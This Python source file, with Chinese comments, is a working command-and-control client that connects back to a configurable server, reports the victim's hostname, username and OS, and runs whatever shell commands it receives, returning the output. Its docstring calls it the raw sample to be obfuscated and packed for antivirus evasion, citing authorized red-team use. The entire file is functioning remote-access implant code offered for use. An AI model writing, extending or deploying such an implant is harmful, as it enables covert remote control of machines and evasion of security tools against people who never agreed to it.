"""C2 客户端（Python 参考实现）。

纯标准库，负责：心跳、接收命令、执行系统命令并回传结果。
这是「免杀处理」之前的原始样本，后续通过 tools/ 里的手段做混淆/打包。

仅用于授权的红队演练与杀软对抗测试。
"""

from __future__ import annotations

import json
import os
import platform
import socket
import subprocess
import sys
import time
import uuid

# 服务端配置（打包前可改成真实地址）
SERVER_HOST = "127.0.0.1"
SERVER_PORT = 4444
AUTH_KEY = ""            # 与服务端一致
BEAT_INTERVAL = 3.0      # 心跳间隔（秒）


def gather_info() -> dict:
    return {
        "hostname": platform.node(),
        "username": getattr(os, "getlogin", lambda: os.environ.get("USER", "?"))(),
        "os": f"{platform.system()} {platform.release()} {platform.machine()}",
        "pid": os.getpid(),
    }


def run_cmd(cmd: str, args: str = "", timeout: int = 30) -> str:
    """执行系统命令并返回输出。"""
    full = cmd + (" " + args if args else "")
    try:
        if sys.platform.startswith("win"):
            proc = subprocess.run(
                full, shell=True, capture_output=True,
                text=True, timeout=timeout, errors="replace")
        else:
            proc = subprocess.run(
                full, shell=True, capture_output=True,
                text=True, timeout=timeout)
        out = proc.stdout + proc.stderr
        return out if out.strip() else "(无输出)"
    except subprocess.TimeoutExpired:
        return "(命令超时)"
    except Exception as e:
        return f"(执行失败: {e})"


def send_line(sock: socket.socket, obj: dict):
    sock.sendall((json.dumps(obj) + "\n").encode("utf-8"))


def recv_line(sock: socket.socket) -> dict:
    buf = b""
    while b"\n" not in buf:
        chunk = sock.recv(4096)
        if not chunk:
            raise ConnectionError("连接断开")
        buf += chunk
    return json.loads(buf.split(b"\n", 1)[0].decode("utf-8"))


def main():
    client_id = uuid.uuid4().hex[:8]
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            sock.connect((SERVER_HOST, SERVER_PORT))
            info = gather_info()
            send_line(sock, {"type": "hello", "client_id": client_id,
                             "auth": AUTH_KEY, **info})
            recv_line(sock)  # ack
            while True:
                # 心跳
                send_line(sock, {"type": "beat", "client_id": client_id})
                try:
                    msg = recv_line(sock)
                except socket.timeout:
                    continue
                if msg.get("type") == "cmd":
                    cmd_id = msg.get("cmd_id", "")
                    cmd = msg.get("cmd", "")
                    args = msg.get("args", "")
                    if cmd == "exit":
                        send_line(sock, {"type": "result", "cmd_id": cmd_id,
                                         "data": "客户端退出"})
                        return
                    data = run_cmd(cmd, args)
                    send_line(sock, {"type": "result", "cmd_id": cmd_id,
                                     "data": data})
                elif msg.get("type") == "sleep":
                    global BEAT_INTERVAL
                    BEAT_INTERVAL = float(msg.get("args", 3))
                time.sleep(BEAT_INTERVAL)
        except (ConnectionError, OSError) as e:
            # 掉线重连
            time.sleep(BEAT_INTERVAL)


if __name__ == "__main__":
    main()
